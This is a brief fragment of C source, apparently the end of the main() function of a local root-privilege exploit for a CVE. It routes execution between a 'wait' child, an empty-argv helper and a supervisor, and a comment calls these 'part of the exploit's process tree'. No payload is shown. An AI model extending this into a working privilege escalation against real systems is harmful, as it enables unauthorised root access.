    /* trace-ids exec probe fast exit. */
    if (argc > 1 && argv[1] && !strcmp(argv[1], "--exec-ok"))
        _exit(0);
    /*
     * The exec'd wait child and the empty-argv exec helper must not create a
     * keeper: they are themselves part of the exploit's process tree.
     */
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return uid0_worker_main(argc, argv);
    if (argc > 0 && argv[0] && argv[0][0] == '\0')
        return uid0_worker_main(argc, argv);
    return cve_lifecycle_supervise(uid0_worker_main, argc, argv);
}
